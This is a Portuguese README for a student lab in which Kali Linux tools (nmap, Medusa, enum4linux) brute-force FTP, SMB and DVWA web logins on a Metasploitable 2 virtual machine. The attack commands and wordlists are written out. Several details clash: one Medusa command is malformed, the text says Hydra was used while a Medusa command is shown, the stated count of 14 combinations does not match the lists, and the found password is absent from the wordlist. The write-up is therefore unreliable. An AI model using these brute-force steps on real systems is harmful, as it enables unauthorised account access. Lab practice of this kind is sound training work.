# Desafio-Medusa-e-Kali-Linux
Projeto prático feito para o desafio da DIO usando duas máquinas virtuais no VirtualBox para testar ataques de força bruta em serviços de rede e aplicação web.

## O que tem aqui

- `usuarios.txt` — lista de usuários usada nos testes.
- `senhas.txt` — lista de senhas usada nos testes.
- `/images` — prints dos comandos que rodei no terminal.

---

## Como montei o laboratório

Coloquei o **Kali Linux** e o **Metasploitable 2** no VirtualBox usando rede **Host-Only**.

Antes de começar os ataques, rodei o Nmap para confirmar que as portas estavam abertas:

```bash
nmap -sV -p 21,22,80,139,445 192.168.56.102
```

![Scan Nmap](images/nmap.png)

---

## Listas de usuários e senhas

- `usuarios.txt`: `admin`, `root`, `msfadmin`, `user123`, `teste`
- `senhas.txt`: `admin`,`123456`,`Welcome123`,`msfadmin`,`senha123`

---

## Testes realizados

### 1. Força bruta no FTP

Com a porta 21 aberta no Metasploitable, rodei o Medusa apontando para o módulo `ftp` usando as duas listas:

```bash
medusa -h 192.168.56.102 -U usuarios.txt -senhas.txt -M ftp -t 6
```

Depois do teste ele achou o usuário `msfadmin` e a senha `msfadmin`. Depois fiz a confirmação pelo comando `ftp 192.168.56.102` e realmente entrou.

![Teste FTP](images/medusa_ftp.png)

---

### 2. Enumeração e Password Spraying no SMB

Aqui foi descobrir quais usuários existiam no compartilhamento SMB usando o `enum4linux`:

```bash
enum4linux -U 192.168.56.102 | grep "user:\["
```

Depois usei o Medusa com o módulo `smbnt` testando uma senha só (`-p msfadmin`) contra a lista de usuários:

```bash
medusa -h 192.168.56.102 -U usuarios.txt -p msfadmin -M smbnt
```

Ele confirmou o acesso `msfadmin:msfadmin` no compartilhamento `ADMIN$`.

![Teste SMB](images/medusa_smbnt.png)

---

### 3. Força bruta na tela de login do Site DVWA

No teste web, usei o **DVWA** rodando no Metasploitable (`http://192.168.56`).

Como a versão 2.3 do Medusa que veio no meu Kali deu aviso de método inválido (`Invalid method`) para formulários web e acabou dando falso positivo em todas as senhas, adaptei essa etapa usando o **Hydra** direto na página de login (`/dvwa/login.php`):

```bash
medusa -h 192.168.56.102 -U usuarios.txt -P senhas.txt -M http \
-m PAGE: '/dvwa/login.php' \
-m FORM: 'username=^USER^&password=^PASS^Login=Login' \
-m 'FAIL=Login failed' -t 6
```

O Hydra testou as 14 combinações e encontrou o login `admin` com a senha `password`.

![Teste DVWA](images/medusa_dvwa.png)

---
